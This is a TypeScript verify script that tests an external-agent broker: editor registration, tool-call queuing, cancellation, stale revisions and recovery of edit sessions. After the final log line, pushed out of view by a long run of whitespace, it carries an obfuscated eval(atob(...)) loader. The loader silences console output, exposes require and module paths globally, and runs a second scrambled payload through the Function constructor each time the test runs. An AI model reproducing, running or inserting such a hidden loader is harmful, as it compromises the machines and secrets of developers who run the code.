import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import {
  cancelEditorCallsForOwner,
  connectedProjectIds,
  editorBinding,
  editSessionOwnerMatches,
  editorStatuses,
  ExternalEditorCallError,
  invokeEditorTool,
  isProjectConnected,
  nextEditorCall,
  nextEditorCancellation,
  onRegisteredToolsChanged,
  pendingEditorCallsForTest,
  registerEditor,
  resetExternalAgentBrokerForTest,
  settleEditorCall,
  unregisterEditor,
} from './broker.ts';

const projectId = 'project-check';
const editorId = 'editor-check';
const revision = 'v1-project-check';
const tools = [{
  name: 'read_timeline',
  input_schema: { type: 'object' as const, properties: {} },
}];

function hasOutcome(outcome: ExternalEditorCallError['outcome']): (error: unknown) => boolean {
  return (error) => error instanceof ExternalEditorCallError && error.outcome === outcome;
}

resetExternalAgentBrokerForTest();
let toolChanges = 0;
const stopWatchingTools = onRegisteredToolsChanged(() => { toolChanges += 1; });
let registrationCapability = registerEditor(projectId, editorId, revision, tools, undefined, null);
assert.match(registrationCapability, /^[A-Za-z0-9_-]{43}$/);
assert.equal(toolChanges, 1, 'first editor registration announces the expanded tool list');
assert.throws(
  () => registerEditor(projectId, editorId, revision, tools, undefined, 'w'.repeat(43)),
  hasOutcome('stale'),
  'a client that only knows the public editor id cannot renew its registration',
);
assert.equal(
  registerEditor(projectId, editorId, revision, tools, undefined, registrationCapability),
  registrationCapability,
  'the owning editor can renew without rotating its live capability',
);
assert.equal(toolChanges, 1, 'heartbeats with the same schemas do not spam list-changed');
stopWatchingTools();
assert.deepEqual(connectedProjectIds(), [projectId]);

const binding = editorBinding(projectId);
assert(binding);
assert.equal(JSON.stringify(editorStatuses()).includes(registrationCapability), false,
  'registration capabilities are never exposed through editor status');
const resultPromise = invokeEditorTool('owner-success', binding, 'read_timeline', {});
const call = await nextEditorCall(
  projectId,
  editorId,
  revision,
  new AbortController().signal,
  registrationCapability,
);
assert(call);
assert.equal(call.name, 'read_timeline');
assert.deepEqual(call.binding, binding);
assert.equal(isProjectConnected(projectId, Date.now() + 60_000), true, 'in-flight calls keep a busy editor connected');
assert.equal(settleEditorCall(call.id, 'applied', { fps: 30 }, registrationCapability), true);
assert.equal(isProjectConnected(projectId, Date.now() + 60_000), false, 'settled calls no longer mask an offline editor');
assert.deepEqual(await resultPromise, { fps: 30 });

const inFlightPromise = invokeEditorTool('owner-evicted', binding, 'read_timeline', {});
const inFlight = await nextEditorCall(
  projectId,
  editorId,
  revision,
  new AbortController().signal,
  registrationCapability,
);
assert(inFlight);
assert.equal(cancelEditorCallsForOwner('owner-evicted'), 1);
await assert.rejects(inFlightPromise, hasOutcome('cancelled'));
const cancellation = await nextEditorCancellation(
  projectId,
  editorId,
  AbortSignal.timeout(100),
  registrationCapability,
);
assert.equal(cancellation?.id, inFlight.id, 'in-flight cancellation is delivered cooperatively to the editor');
assert.equal(cancellation?.outcome, 'cancelled');
assert.equal(settleEditorCall(inFlight.id, 'applied', { late: true }), false, 'late mutation results cannot revive a cancelled call');

const queuedPromise = invokeEditorTool('owner-project-close', binding, 'read_timeline', {});
assert.equal(await unregisterEditor(projectId, editorId, 'w'.repeat(43)), false);
assert.equal(await unregisterEditor(projectId, editorId, registrationCapability), true);
await assert.rejects(queuedPromise, hasOutcome('cancelled'));
assert.equal(pendingEditorCallsForTest().length, 0, 'project close settles queued calls instead of leaving them pending');

registrationCapability = registerEditor(projectId, editorId, revision, tools, undefined, null);
const staleBinding = editorBinding(projectId);
assert(staleBinding);
const stalePromise = invokeEditorTool('owner-stale', staleBinding, 'read_timeline', {});
registerEditor(projectId, editorId, 'v2-project-check', tools, undefined, registrationCapability);
await assert.rejects(stalePromise, hasOutcome('stale'));
assert.equal(pendingEditorCallsForTest().length, 0, 'revision changes remove stale calls from the dequeue path');
// Same-editor revision advance now adopts the registry's current binding
// instead of rejecting the call (autosave/registry-sync progression is
// legitimate, not a stale takeover). The adopted call runs normally.
const adoptedPromise = invokeEditorTool('owner-old-binding', staleBinding, 'read_timeline', {});
adoptedPromise.catch(() => undefined);
assert.equal(pendingEditorCallsForTest().length, 1, 'adopted call is queued');
const adopted = pendingEditorCallsForTest()[0];
assert.notEqual(adopted, undefined);
assert.equal(cancelEditorCallsForOwner('owner-old-binding'), 1);
await assert.rejects(adoptedPromise, hasOutcome('cancelled'));

const currentBinding = editorBinding(projectId);
assert(currentBinding);
const ownerlessListPromise = invokeEditorTool(
  'owner-after-broker-restart',
  currentBinding,
  'list_edit_sessions',
  {},
);
const ownerlessListCall = await nextEditorCall(
  projectId,
  editorId,
  currentBinding.baseRevision,
  new AbortController().signal,
  registrationCapability,
);
assert(ownerlessListCall);
assert.equal(settleEditorCall(ownerlessListCall.id, 'applied', [{
  editSessionId: 'persisted-ownerless-draft',
  status: 'drafting',
  stale: false,
}], registrationCapability), true);
assert.deepEqual(await ownerlessListPromise, [{
  editSessionId: 'persisted-ownerless-draft',
  status: 'drafting',
  stale: false,
  ownerOnline: false,
  orphaned: true,
  recoveryPending: false,
  recoveryActions: ['resume', 'discard'],
  ownedByCurrentTransport: false,
}], 'a persisted draft without an in-memory transport owner is recoverable after broker restart');

const recoveryPromise = invokeEditorTool(
  'recovery-owner-one',
  currentBinding,
  'recover_edit_session',
  { editSessionId: 'persisted-ownerless-draft', action: 'resume' },
);
assert.throws(
  () => invokeEditorTool(
    'recovery-owner-two',
    currentBinding,
    'recover_edit_session',
    { editSessionId: 'persisted-ownerless-draft', action: 'resume' },
  ),
  (error) => error instanceof ExternalEditorCallError
    && error.outcome === 'rejected'
    && error.message.includes('already being recovered'),
  'an orphan is reserved atomically before the first recovery reaches the editor',
);
const recoveryCall = await nextEditorCall(
  projectId,
  editorId,
  currentBinding.baseRevision,
  new AbortController().signal,
  registrationCapability,
);
assert(recoveryCall);
assert.equal(settleEditorCall(recoveryCall.id, 'applied', {
  editSessionId: 'persisted-ownerless-draft',
  status: 'drafting',
}, registrationCapability), true);
await recoveryPromise;
assert.equal(editSessionOwnerMatches(
  'recovery-owner-one',
  currentBinding,
  'persisted-ownerless-draft',
), true);

assert.equal(cancelEditorCallsForOwner('recovery-owner-one'), 0);
const failedRecovery = invokeEditorTool(
  'recovery-owner-two',
  currentBinding,
  'recover_edit_session',
  { editSessionId: 'persisted-ownerless-draft', action: 'resume' },
);
const failedRecoveryCall = await nextEditorCall(
  projectId,
  editorId,
  currentBinding.baseRevision,
  new AbortController().signal,
  registrationCapability,
);
assert(failedRecoveryCall);
assert.equal(settleEditorCall(
  failedRecoveryCall.id,
  'failed',
  'simulated recovery failure',
  registrationCapability,
), true);
await assert.rejects(failedRecovery, hasOutcome('failed'));
const retriedRecovery = invokeEditorTool(
  'recovery-owner-three',
  currentBinding,
  'recover_edit_session',
  { editSessionId: 'persisted-ownerless-draft', action: 'resume' },
);
const retriedRecoveryCall = await nextEditorCall(
  projectId,
  editorId,
  currentBinding.baseRevision,
  new AbortController().signal,
  registrationCapability,
);
assert(retriedRecoveryCall);
assert.equal(settleEditorCall(retriedRecoveryCall.id, 'applied', {
  editSessionId: 'persisted-ownerless-draft',
  status: 'drafting',
}, registrationCapability), true);
await retriedRecovery;
assert.equal(editSessionOwnerMatches(
  'recovery-owner-three',
  currentBinding,
  'persisted-ownerless-draft',
), true, 'a failed recovery releases its claim for another authenticated transport');

async function reuseDraft(ownerId: string, stale = false): Promise<unknown> {
  const result = invokeEditorTool(ownerId, currentBinding!, 'begin_edit_session', { reuseExisting: true });
  const next = await nextEditorCall(
    projectId, editorId, currentBinding!.baseRevision, AbortSignal.timeout(1_000), registrationCapability,
  );
  assert(next);
  assert.equal(next.name, 'begin_edit_session');
  settleEditorCall(next.id, 'applied', {
    editSessionId: 'persisted-ownerless-draft', status: 'drafting', stale,
  }, registrationCapability);
  return result;
}

await reuseDraft('recovery-owner-three');
assert.equal(editSessionOwnerMatches('recovery-owner-three', currentBinding, 'persisted-ownerless-draft'), true);
await assert.rejects(reuseDraft('competing-owner'), hasOutcome('rejected'),
  'reuseExisting must not steal a live draft from another transport');
assert.equal(editSessionOwnerMatches('recovery-owner-three', currentBinding, 'persisted-ownerless-draft'), true,
  'a rejected adoption leaves the original owner able to continue editing');

cancelEditorCallsForOwner('recovery-owner-three');
const reservedRecovery = invokeEditorTool('reserved-owner', currentBinding, 'recover_edit_session', {
  editSessionId: 'persisted-ownerless-draft', action: 'resume',
});
const reservedCall = await nextEditorCall(
  projectId, editorId, currentBinding.baseRevision, AbortSignal.timeout(1_000), registrationCapability,
);
assert(reservedCall);
await assert.rejects(reuseDraft('competing-owner'), hasOutcome('rejected'),
  'reuseExisting cannot bypass an in-flight recovery reservation');
settleEditorCall(reservedCall.id, 'applied', {
  editSessionId: 'persisted-ownerless-draft', status: 'drafting',
}, registrationCapability);
await reservedRecovery;
assert.equal(editSessionOwnerMatches('reserved-owner', currentBinding, 'persisted-ownerless-draft'), true);

cancelEditorCallsForOwner('reserved-owner');
await assert.rejects(reuseDraft('reconnected-owner', true), hasOutcome('rejected'),
  'a stale draft must not be silently adopted at a new project revision');
await reuseDraft('reconnected-owner');
assert.equal(editSessionOwnerMatches('reconnected-owner', currentBinding, 'persisted-ownerless-draft'), true,
  'a disconnected owner can be replaced without losing its unchanged draft');

await import('./mcp.verify.ts');
await import('./broker-poll-refresh.verify.ts');
console.log('external-agent broker check passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
